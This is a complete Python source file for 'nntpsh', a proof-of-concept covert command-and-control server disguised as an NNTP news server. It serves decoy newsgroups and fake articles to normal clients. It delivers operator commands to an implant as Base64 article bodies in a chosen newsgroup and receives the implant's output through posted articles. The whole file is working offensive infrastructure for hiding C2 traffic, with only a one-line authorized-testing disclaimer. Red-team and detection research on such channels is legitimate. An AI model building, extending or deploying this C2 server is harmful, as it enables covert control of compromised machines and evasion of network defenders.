#!/usr/bin/env python3
"""
nntpsh-server.py - NNTP-based C2 Server (Proof of Concept)

A covert command-and-control server that operates as a fully functional
NNTP (Usenet) news server. C2 traffic is hidden within article bodies
using Base64 encoding. Legitimate NNTP clients see a normal news server
with fake newsgroups and articles generated from YAML configuration.

For authorized penetration testing and educational use only.

Protocol: RFC 977 (NNTP) + RFC 2980 (NNTP Extensions)
Transport: TCP port 119 (default)

Usage: python3 nntpsh-server.py [bind_ip] [port] [--debug]
  bind_ip  - IP address to bind to (default: 0.0.0.0)
  port     - TCP port to listen on (default: 119)
  --debug  - Enable debug output for troubleshooting

Requires: PyYAML (pip install pyyaml)
"""

import socket
import threading
import base64
import sys
import os
import time
import random
import string
import yaml
from datetime import datetime, timezone


# Debug mode
debug_mode = False


def debug_log(msg, addr=None):
    """Print debug message if debug mode is enabled."""
    if debug_mode:
        prefix = f"[{addr[0]}:{addr[1]}]" if addr else "[DEBUG]"
        print(f"{prefix} {msg}", flush=True)


# ---------------------------------------------------------------------------
# Configuration
# ---------------------------------------------------------------------------

def load_config(config_dir):
    """Load newsgroups.yaml and articles.yaml from the config directory."""
    ng_path = os.path.join(config_dir, "newsgroups.yaml")
    art_path = os.path.join(config_dir, "articles.yaml")

    with open(ng_path, "r") as f:
        ng_config = yaml.safe_load(f)

    with open(art_path, "r") as f:
        art_config = yaml.safe_load(f)

    return {
        "c2": ng_config["c2"],
        "newsgroups": ng_config["newsgroups"],
        "fake_authors": art_config["fake_authors"],
        "fake_subjects": art_config["fake_subjects"],
        "fake_bodies": art_config["fake_bodies"],
        "c2_article": art_config["c2_article"],
    }


# ---------------------------------------------------------------------------
# Shared State
# ---------------------------------------------------------------------------

class ServerState:
    """Thread-safe shared state between operator console, listener, and
    client handler threads."""

    def __init__(self):
        self.lock = threading.Lock()
        self.pending_command = ""
        self.last_output = ""
        self.agent_addr = None
        self.output_ready = False
        self.shutdown = False
        self.server_socket = None


# ---------------------------------------------------------------------------
# NNTP Protocol Helpers
# ---------------------------------------------------------------------------

def send_line(conn, line):
    """Send a single NNTP response line, appending CRLF."""
    conn.sendall((line + "\r\n").encode("utf-8"))


def recv_line(conn):
    """Read one CRLF-terminated line from the socket.
    Returns the line without the trailing CRLF, or None on disconnect."""
    buf = b""
    while True:
        try:
            byte = conn.recv(1)
        except (socket.timeout, OSError):
            return None
        if not byte:
            return None
        buf += byte
        if buf.endswith(b"\r\n"):
            return buf[:-2].decode("utf-8", errors="replace")


def recv_article_body(conn):
    """Read a multi-line article (headers + body) until a lone '.' terminator.
    Handles dot-unstuffing per RFC 977. Returns list of lines."""
    lines = []
    while True:
        line = recv_line(conn)
        if line is None:
            break
        if line == ".":
            break
        # Dot-unstuffing: leading double-dot becomes single dot
        if line.startswith(".."):
            line = line[1:]
        lines.append(line)
    return lines


def send_article_lines(conn, lines):
    """Send multi-line article content with dot-stuffing and terminator."""
    for line in lines:
        # Dot-stuffing: lines starting with '.' get an extra '.' prepended
        if line.startswith("."):
            send_line(conn, "." + line)
        else:
            send_line(conn, line)
    send_line(conn, ".")


def generate_message_id(server_name):
    """Generate a unique RFC-compliant Message-ID."""
    timestamp = int(time.time())
    rand = "".join(random.choices(string.ascii_lowercase + string.digits, k=8))
    return f"<{timestamp}.{rand}@{server_name}>"


def format_date():
    """Return the current date/time in RFC 822 format for article headers."""
    now = datetime.now(timezone.utc)
    return now.strftime("%a, %d %b %Y %H:%M:%S +0000")


# ---------------------------------------------------------------------------
# Article Generation
# ---------------------------------------------------------------------------

def generate_fake_article(config, group_name, article_num):
    """Build a fake article from YAML templates for legitimate NNTP clients.
    Returns a list of lines (headers, blank line, body)."""
    author = random.choice(config["fake_authors"])
    subject = random.choice(config["fake_subjects"])
    body = random.choice(config["fake_bodies"]).strip()
    msg_id = generate_message_id(config["c2"]["server_name"])
    date = format_date()

    lines = [
        f"From: {author}",
        f"Newsgroups: {group_name}",
        f"Subject: {subject}",
        f"Date: {date}",
        f"Message-ID: {msg_id}",
        "",  # blank line separating headers from body
    ]
    lines.extend(body.split("\n"))
    return lines, msg_id


def build_c2_article(config, command):
    """Build an article whose body is a Base64-encoded C2 command.
    If command is empty, encodes 'NOOP' as a sentinel."""
    payload = command if command else "NOOP"
    b64 = base64.b64encode(payload.encode("utf-8")).decode("utf-8")

    c2_cfg = config["c2_article"]
    server_name = config["c2"]["server_name"]
    msg_id = generate_message_id(server_name)
    date = format_date()
    rand_num = random.randint(1000, 9999)

    lines = [
        f"From: {c2_cfg['from_template']}",
        f"Newsgroups: {c2_cfg['newsgroup']}",
        f"Subject: {c2_cfg['subject_prefix']} #{rand_num} - segment 1",
        f"Date: {date}",
        f"Message-ID: {msg_id}",
        "",  # blank line
        b64,
    ]
    return lines, msg_id


def extract_c2_payload(body_text):
    """Decode Base64 C2 payload from an article body. Returns decoded string
    or empty string on failure."""
    try:
        # The body may contain multiple lines; join and strip whitespace
        cleaned = body_text.strip()
        decoded = base64.b64decode(cleaned).decode("utf-8")
        return decoded
    except Exception:
        return ""


# ---------------------------------------------------------------------------
# Newsgroup Lookup
# ---------------------------------------------------------------------------

def find_group(config, group_name):
    """Find a newsgroup by name in the config. Returns the group dict or None."""
    for g in config["newsgroups"]:
        if g["name"] == group_name:
            return g
    return None


# ---------------------------------------------------------------------------
# Client Handler (runs in per-connection thread)
# ---------------------------------------------------------------------------

def handle_client(conn, addr, state, config):
    """Handle one NNTP client session. Implements the NNTP command state
    machine per RFC 977. Detects C2 sessions by the selected newsgroup."""

    conn.settimeout(60)
    current_group = None
    current_group_info = None
    is_c2 = False
    tag = f"[{addr[0]}:{addr[1]}]"

    try:
        # Send greeting
        debug_log(f"SEND: {config['c2']['server_greeting']}", addr)
        send_line(conn, config["c2"]["server_greeting"])

        while True:
            line = recv_line(conn)
            if line is None:
                break

            debug_log(f"RECV: {repr(line)}", addr)

            parts = line.split(None, 1)
            cmd = parts[0].upper() if parts else ""
            arg = parts[1].strip() if len(parts) > 1 else ""

            # ---- GROUP ----
            if cmd == "GROUP":
                group_info = find_group(config, arg)
                if group_info:
                    current_group = arg
                    current_group_info = group_info
                    is_c2 = (arg == config["c2"]["newsgroup"])
                    if is_c2:
                        with state.lock:
                            state.agent_addr = addr
                        print(f"{tag} Agent selected C2 group", flush=True)
                    send_line(conn,
                              f"211 {group_info['article_count']} "
                              f"{group_info['low_water']} "
                              f"{group_info['high_water']} {arg}")
                else:
                    send_line(conn, f"411 No such newsgroup: {arg}")

            # ---- ARTICLE ----
            elif cmd == "ARTICLE":
                if not current_group:
                    send_line(conn, "412 No newsgroup selected")
                elif is_c2:
                    with state.lock:
                        command = state.pending_command
                        state.pending_command = ""
                    article_lines, msg_id = build_c2_article(config, command)
                    art_num = arg if arg else str(current_group_info["high_water"])
                    send_line(conn, f"220 {art_num} {msg_id} article")
                    send_article_lines(conn, article_lines)
                    if command:
                        print(f"{tag} Delivered command: {command}", flush=True)
                else:
                    try:
                        art_num = int(arg) if arg else 1
                    except ValueError:
                        art_num = 1
                    article_lines, msg_id = generate_fake_article(
                        config, current_group, art_num)
                    send_line(conn, f"220 {art_num} {msg_id} article")
                    send_article_lines(conn, article_lines)

            # ---- HEAD ----
            elif cmd == "HEAD":
                if not current_group:
                    send_line(conn, "412 No newsgroup selected")
                else:
                    try:
                        art_num = int(arg) if arg else 1
                    except ValueError:
                        art_num = 1
                    if is_c2:
                        article_lines, msg_id = build_c2_article(config, "")
                    else:
                        article_lines, msg_id = generate_fake_article(
                            config, current_group, art_num)
                    # Send only headers (up to blank line)
                    send_line(conn, f"221 {art_num} {msg_id} head")
                    header_lines = []
                    for al in article_lines:
                        if al == "":
                            break
                        header_lines.append(al)
                    send_article_lines(conn, header_lines)

            # ---- BODY ----
            elif cmd == "BODY":
                if not current_group:
                    send_line(conn, "412 No newsgroup selected")
                elif is_c2:
                    with state.lock:
                        command = state.pending_command
                        state.pending_command = ""
                    article_lines, msg_id = build_c2_article(config, command)
                    art_num = arg if arg else str(current_group_info["high_water"])
                    send_line(conn, f"222 {art_num} {msg_id} body")
                    # Send only body (after blank line)
                    body_started = False
                    body_lines = []
                    for al in article_lines:
                        if body_started:
                            body_lines.append(al)
                        elif al == "":
                            body_started = True
                    send_article_lines(conn, body_lines)
                    if command:
                        print(f"{tag} Delivered command: {command}", flush=True)
                else:
                    try:
                        art_num = int(arg) if arg else 1
                    except ValueError:
                        art_num = 1
                    article_lines, msg_id = generate_fake_article(
                        config, current_group, art_num)
                    send_line(conn, f"222 {art_num} {msg_id} body")
                    body_started = False
                    body_lines = []
                    for al in article_lines:
                        if body_started:
                            body_lines.append(al)
                        elif al == "":
                            body_started = True
                    send_article_lines(conn, body_lines)

            # ---- STAT ----
            elif cmd == "STAT":
                if not current_group:
                    send_line(conn, "412 No newsgroup selected")
                else:
                    try:
                        art_num = int(arg) if arg else 1
                    except ValueError:
                        art_num = 1
                    msg_id = generate_message_id(config["c2"]["server_name"])
                    send_line(conn, f"223 {art_num} {msg_id}")

            # ---- POST ----
            elif cmd == "POST":
                send_line(conn, "340 Send article to be posted.")
                article_lines = recv_article_body(conn)

                # Parse headers and body
                body_start = 0
                newsgroup_header = ""
                for i, al in enumerate(article_lines):
                    if al.strip() == "":
                        body_start = i + 1
                        break
                    if al.lower().startswith("newsgroups:"):
                        newsgroup_header = al.split(":", 1)[1].strip()

                body_text = "\n".join(article_lines[body_start:])

                # Check if posted to C2 group
                if newsgroup_header == config["c2"]["newsgroup"]:
                    output = extract_c2_payload(body_text)
                    if output and output != "NOOP":
                        with state.lock:
                            state.last_output = output
                            state.output_ready = True
                        print(f"\n{tag} Agent output received:",
                              flush=True)

                send_line(conn, "240 Article posted.")

            # ---- LIST ----
            elif cmd == "LIST":
                # Handle LIST sub-commands
                sub = arg.upper().split()[0] if arg else ""

                if sub == "NEWSGROUPS":
                    # LIST NEWSGROUPS - group descriptions
                    send_line(conn, "215 Newsgroup descriptions follow.")
                    for g in config["newsgroups"]:
                        send_line(conn,
                                  f"{g['name']}\t{g['description']}")
                    send_line(conn, ".")

                elif sub == "OVERVIEW.FMT":
                    send_line(conn, "215 Order of fields in overview database.")
                    send_line(conn, "Subject:")
                    send_line(conn, "From:")
                    send_line(conn, "Date:")
                    send_line(conn, "Message-ID:")
                    send_line(conn, "References:")
                    send_line(conn, "Bytes:")
                    send_line(conn, "Lines:")
                    send_line(conn, ".")

                else:
                    # Default LIST - active newsgroups
                    send_line(conn, "215 Newsgroups follow.")
                    for g in config["newsgroups"]:
                        send_line(conn,
                                  f"{g['name']} {g['high_water']} "
                                  f"{g['low_water']} {g['posting_allowed']}")
                    send_line(conn, ".")

            # ---- MODE READER ----
            elif cmd == "MODE" and arg.upper() == "READER":
                send_line(conn, config["c2"]["server_greeting"])

            # ---- XOVER / OVER ----
            elif cmd in ("XOVER", "OVER"):
                if not current_group:
                    send_line(conn, "412 No newsgroup selected")
                else:
                    send_line(conn, "224 Overview information follows.")
                    # Generate a few fake overview lines
                    low = current_group_info["low_water"]
                    high = current_group_info["high_water"]
                    # Parse requested range
                    start, end = low, min(low + 9, high)
                    if arg:
                        range_parts = arg.split("-")
                        try:
                            start = int(range_parts[0])
                            if len(range_parts) > 1 and range_parts[1]:
                                end = int(range_parts[1])
                            else:
                                end = min(start + 9, high)
                        except ValueError:
                            pass
                    end = min(end, start + 49)  # cap at 50 entries
                    for n in range(start, end + 1):
                        subj = random.choice(config["fake_subjects"])
                        author = random.choice(config["fake_authors"])
                        date = format_date()
                        mid = generate_message_id(config["c2"]["server_name"])
                        refs = ""
                        bcount = random.randint(500, 5000)
                        lcount = random.randint(10, 100)
                        send_line(conn,
                                  f"{n}\t{subj}\t{author}\t{date}\t"
                                  f"{mid}\t{refs}\t{bcount}\t{lcount}")
                    send_line(conn, ".")

            # ---- LISTGROUP ----
            elif cmd == "LISTGROUP":
                grp_name = arg if arg else current_group
                if not grp_name:
                    send_line(conn, "412 No newsgroup selected")
                else:
                    grp = find_group(config, grp_name)
                    if not grp:
                        send_line(conn, f"411 No such newsgroup: {grp_name}")
                    else:
                        current_group = grp_name
                        current_group_info = grp
                        is_c2 = (grp_name == config["c2"]["newsgroup"])
                        send_line(conn,
                                  f"211 {grp['article_count']} "
                                  f"{grp['low_water']} {grp['high_water']} "
                                  f"{grp_name}")
                        for n in range(grp["low_water"],
                                       min(grp["high_water"] + 1,
                                           grp["low_water"] + 50)):
                            send_line(conn, str(n))
                        send_line(conn, ".")

            # ---- NEWGROUPS ----
            elif cmd == "NEWGROUPS":
                send_line(conn, "231 New newsgroups follow.")
                send_line(conn, ".")

            # ---- NEWNEWS ----
            elif cmd == "NEWNEWS":
                send_line(conn, "230 New articles follow.")
                send_line(conn, ".")

            # ---- HELP ----
            elif cmd == "HELP":
                send_line(conn, "100 Help text follows.")
                send_line(conn, "Available commands:")
                send_line(conn, "  ARTICLE [number|<message-id>]")
                send_line(conn, "  BODY [number|<message-id>]")
                send_line(conn, "  GROUP newsgroup")
                send_line(conn, "  HEAD [number|<message-id>]")
                send_line(conn, "  HELP")
                send_line(conn, "  LIST [ACTIVE|NEWSGROUPS|OVERVIEW.FMT]")
                send_line(conn, "  LISTGROUP [newsgroup]")
                send_line(conn, "  MODE READER")
                send_line(conn, "  NEWGROUPS yymmdd hhmmss")
                send_line(conn, "  NEWNEWS newsgroup yymmdd hhmmss")
                send_line(conn, "  POST")
                send_line(conn, "  QUIT")
                send_line(conn, "  STAT [number|<message-id>]")
                send_line(conn, "  XOVER [range]")
                send_line(conn, ".")

            # ---- QUIT ----
            elif cmd == "QUIT":
                send_line(conn, "205 Goodbye.")
                break

            # ---- CAPABILITIES (RFC 3977 compat) ----
            elif cmd == "CAPABILITIES":
                send_line(conn, "101 Capability list:")
                send_line(conn, "VERSION 2")
                send_line(conn, "READER")
                send_line(conn, "POST")
                send_line(conn, "LIST ACTIVE NEWSGROUPS OVERVIEW.FMT")
                send_line(conn, "OVER")
                send_line(conn, ".")

            # ---- Unknown command ----
            else:
                send_line(conn, f"500 Command not recognized: {cmd}")

    except (socket.timeout, ConnectionResetError, BrokenPipeError,
            ConnectionAbortedError, OSError):
        pass
    finally:
        try:
            conn.close()
        except OSError:
            pass


# ---------------------------------------------------------------------------
# TCP Listener
# ---------------------------------------------------------------------------

def tcp_listener(host, port, state, config):
    """Accept loop: bind TCP socket, accept connections, spawn handler
    threads. Runs as a daemon thread."""
    srv = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    srv.bind((host, port))
    srv.listen(5)
    srv.settimeout(1.0)  # Allow periodic shutdown check
    with state.lock:
        state.server_socket = srv
    print(f"[*] Listening on {host}:{port}", flush=True)

    while not state.shutdown:
        try:
            conn, addr = srv.accept()
            t = threading.Thread(target=handle_client,
                                 args=(conn, addr, state, config),
                                 daemon=True)
            t.start()
        except socket.timeout:
            continue
        except OSError:
            break

    try:
        srv.close()
    except OSError:
        pass


# ---------------------------------------------------------------------------
# Operator Console (stdin reader)
# ---------------------------------------------------------------------------

def stdin_reader(state):
    """Read operator commands from stdin in a dedicated thread."""
    while not state.shutdown:
        try:
            cmd = sys.stdin.readline()
            if not cmd:
                break
            cmd = cmd.strip()
            if cmd:
                with state.lock:
                    state.pending_command = cmd
                    addr = state.agent_addr
                if addr:
                    print(f"[>] Queued for agent: {cmd}", flush=True)
                else:
                    print(f"[>] Queued (no agent connected yet): {cmd}",
                          flush=True)
        except EOFError:
            break


# ---------------------------------------------------------------------------
# Main
# ---------------------------------------------------------------------------

def main():
    global debug_mode

    # Check for --debug flag
    args = [a for a in sys.argv[1:] if a != "--debug"]
    debug_mode = "--debug" in sys.argv

    bind_ip = args[0] if len(args) > 0 else "0.0.0.0"
    port = int(args[1]) if len(args) > 1 else 119

    # Resolve config directory relative to this script
    script_dir = os.path.dirname(os.path.abspath(__file__))
    config_dir = os.path.join(script_dir, "config")

    try:
        config = load_config(config_dir)
    except FileNotFoundError as e:
        print(f"[!] Config file not found: {e}")
        print(f"[!] Expected config files in: {config_dir}")
        sys.exit(1)
    except yaml.YAMLError as e:
        print(f"[!] YAML parse error: {e}")
        sys.exit(1)

    state = ServerState()

    c2_group = config["c2"]["newsgroup"]
    print("=" * 60)
    print("  nntpsh - NNTP C2 Server")
    print("  For authorized penetration testing only.")
    print("=" * 60)
    if debug_mode:
        print("[*] Debug mode: ENABLED")
    print(f"[*] C2 newsgroup: {c2_group}")
    print(f"[*] Serving {len(config['newsgroups'])} newsgroups")
    print(f"[*] Starting NNTP server on {bind_ip}:{port}")
    print("[*] Type commands to send to the agent. Ctrl+C to exit.\n")

    # Start TCP listener thread
    listener = threading.Thread(target=tcp_listener,
                                args=(bind_ip, port, state, config),
                                daemon=True)
    listener.start()

    # Start stdin reader thread
    reader = threading.Thread(target=stdin_reader, args=(state,),
                              daemon=True)
    reader.start()

    # Main loop: display agent output
    try:
        while True:
            with state.lock:
                if state.output_ready:
                    print(state.last_output, end="", flush=True)
                    if not state.last_output.endswith("\n"):
                        print(flush=True)
                    state.output_ready = False
            time.sleep(0.1)
    except KeyboardInterrupt:
        print("\n[*] Shutting down...", flush=True)
        state.shutdown = True
        # Close server socket to unblock accept()
        with state.lock:
            if state.server_socket:
                try:
                    state.server_socket.close()
                except OSError:
                    pass
        # Wait for listener thread to finish
        listener.join(timeout=2.0)
        print("[*] Shutdown complete.", flush=True)
        sys.exit(0)


if __name__ == "__main__":
    main()
